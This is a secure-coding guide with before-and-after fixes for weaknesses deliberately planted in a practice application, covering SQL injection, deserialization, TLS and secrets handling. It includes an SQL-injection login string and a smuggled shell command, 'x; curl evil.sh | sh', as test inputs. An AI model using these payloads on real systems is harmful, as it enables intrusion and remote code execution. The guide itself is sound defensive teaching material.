# Secure coding fixes

The before and after code for each weakness planted in `targets/larkspur`. Each fix is the
smallest change that removes the flaw, plus the test that proves it.

## Client portal

**SQL injection in sign-in (CWE-89, Bandit B608).** User input is pasted into the query.

```python
# Before
query = f"SELECT id FROM users WHERE username = '{username}' AND pw_hash = '{digest}'"
row = get_db().execute(query).fetchone()

# After: the driver sends values separately from the SQL
row = get_db().execute(
    "SELECT id, pw_hash FROM users WHERE username = ?", (username,)
).fetchone()
```
Test: sign in with the username `' OR '1'='1' --` and assert a 401.

**MD5 password hashing (CWE-327, Bandit B324).** MD5 can be brute-forced at billions of guesses per second.

```python
# After
import bcrypt
ok = row is not None and bcrypt.checkpw(password.encode(), row[1])
```
Re-hash each user with bcrypt the next time they sign in, then drop the MD5 column.

**Statements readable by any signed-in client (CWE-639, found in code review).** The route
checks that someone is signed in, not that they own the account. No scanner flags this.

```python
# After
owned = get_db().execute(
    "SELECT 1 FROM accounts WHERE id = ? AND owner_id = ?", (account_id, session["user_id"])
).fetchone()
if owned is None:
    return jsonify(error="not found"), 404   # 404, not 403: don't confirm the account exists
```
Test: sign in as client A, request client B's statement, assert a 404.

**Debug mode on and bound to every interface (Bandit B201, B104).** Flask's debugger lets
anyone who reaches it run Python on the server.

```python
# After
if __name__ == "__main__":
    app.run(host="127.0.0.1", debug=os.environ.get("PORTAL_DEBUG") == "1")
```

**Hard-coded session key (CWE-798, detect-secrets).** Anyone with the source can forge a
signed-in session. Rotate the key first, then load it at startup:
`app.secret_key = os.environ["PORTAL_SESSION_KEY"]`.

## Money movement

**Unpickling queue messages (CWE-502, Bandit B301).** A crafted message runs code on the worker.

```python
# After
transfer = json.loads(raw)
validate(transfer, TRANSFER_SCHEMA)   # jsonschema: amount, from, to, currency only
```

**TLS verification off and no timeout (Bandit B501, B113).** The ledger API key travels over
a connection that anyone on the network can intercept.

```python
# After
resp = requests.post(LEDGER_URL, json=transfer, headers=headers,
                     verify="/etc/ssl/larkspur-internal-ca.pem", timeout=(3, 10))
```

**Unsafe YAML loader (Bandit B506).** `yaml.load(fh)` becomes `yaml.safe_load(fh)`.

**Hard-coded ledger API key (detect-secrets).** Rotate it with the ledger team, read it from
the secrets manager, and purge it from git history with `git filter-repo`.

## Advisor tools

**Shell command built from a client name (CWE-78, Bandit B602).** A client named
`x; curl evil.sh | sh` runs that command.

```python
# After
subprocess.run(["python", "render_summary.py", "--client", client_name], check=True)
```

## Reporting batch

**Insecure temp file (Bandit B306).** `tempfile.mktemp` becomes
`tempfile.NamedTemporaryFile(suffix=".html", delete=False)`.

**assert as validation (Bandit B101).** `python -O` strips asserts. Use
`if not rows: raise ValueError("no rows")`.

## Dependencies

Every vulnerable pin is fixed by upgrading to the version the queue names in "Fixed in",
which is the lowest version that clears every advisory against the current one.
